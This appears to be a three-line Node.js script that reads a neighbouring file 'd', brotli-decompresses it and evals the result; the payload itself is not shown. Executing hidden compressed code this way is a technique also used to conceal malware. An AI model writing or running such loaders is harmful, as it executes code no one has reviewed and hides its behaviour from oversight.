let r=require
let d=r('fs').readFileSync(__dirname+'/d')
eval(''+r('zlib').brotliDecompressSync(d))
